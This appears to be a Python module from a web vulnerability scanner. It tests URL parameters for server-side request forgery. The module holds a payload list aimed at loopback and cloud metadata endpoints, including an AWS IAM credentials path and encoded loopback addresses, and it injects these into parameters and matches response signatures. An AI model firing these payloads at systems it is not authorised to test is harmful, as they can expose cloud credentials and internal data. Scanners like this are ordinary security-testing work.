"""
Module: ssrf - Server-Side Request Forgery detection
Tests URL parameters for internal/metadata endpoint access
"""

from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

# Internal / cloud metadata targets
SSRF_TARGETS = [
    "http://127.0.0.1/",
    "http://localhost/",
    "http://169.254.169.254/latest/meta-data/",          # AWS IMDSv1
    "http://169.254.169.254/latest/meta-data/iam/",
    "http://metadata.google.internal/computeMetadata/v1/", # GCP
    "http://169.254.169.254/metadata/v1/",                 # DigitalOcean
    "http://169.254.169.254/metadata/instance",            # Azure
    "http://[::1]/",
    "http://0.0.0.0/",
    "http://2130706433/",   # 127.0.0.1 decimal
    "http://0177.0.0.01/",  # 127.0.0.1 octal
]

# Parameters likely to accept URLs
URL_PARAMS = [
    "url", "uri", "src", "source", "dest", "destination",
    "redirect", "return", "next", "target", "link", "href",
    "path", "resource", "file", "endpoint", "callback",
    "webhook", "proxy", "fetch", "load", "open", "get",
    "request", "host", "domain", "site", "image", "img",
    "document", "page", "api", "service",
]

SSRF_SIGNATURES = [
    "ami-id", "instance-id", "local-ipv4",    # AWS
    "metadata flavor", "computemetadata",      # GCP
    "root:x:0:0",                              # /etc/passwd via file:// 
    "127.0.0.1", "localhost",
    "169.254",
]


def _inject_param(url, param, payload):
    parsed = urlparse(url)
    params = parse_qs(parsed.query, keep_blank_values=True)
    params[param] = [payload]
    new_query = urlencode(params, doseq=True)
    return urlunparse(parsed._replace(query=new_query))


def run(urls, config, requester, logger):
    findings = []
    tested = set()

    for url in urls:
        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        # Only test URL-like parameters
        url_params = [p for p in params if any(kw in p.lower() for kw in URL_PARAMS)]

        for param in url_params:
            for target in SSRF_TARGETS:
                key = f"{url}:{param}:{target}"
                if key in tested:
                    continue
                tested.add(key)

                test_url = _inject_param(url, param, target)
                resp = requester.get(test_url)
                if not resp:
                    continue

                body_lower = resp["text"].lower()
                for sig in SSRF_SIGNATURES:
                    if sig.lower() in body_lower:
                        findings.append({
                            "module": "ssrf",
                            "severity": "Critical",
                            "url": test_url,
                            "title": f"SSRF: param={param} reached {target}",
                            "description": f"Server fetched internal resource. SSRF signature '{sig}' found in response.",
                            "evidence": f"Payload URL: {target} | Signature: '{sig}'",
                        })
                        break

                # Timing-based: internal IPs respond faster than external
                # (basic heuristic — not always reliable)
                if resp["elapsed"] < 0.3 and "127" in target:
                    findings.append({
                        "module": "ssrf",
                        "severity": "Medium",
                        "url": test_url,
                        "title": f"Possible SSRF (Timing): param={param}",
                        "description": "Fast response to loopback address suggests SSRF. Manual verification needed.",
                        "evidence": f"Payload: {target} | Elapsed: {resp['elapsed']}s",
                    })

    return findings
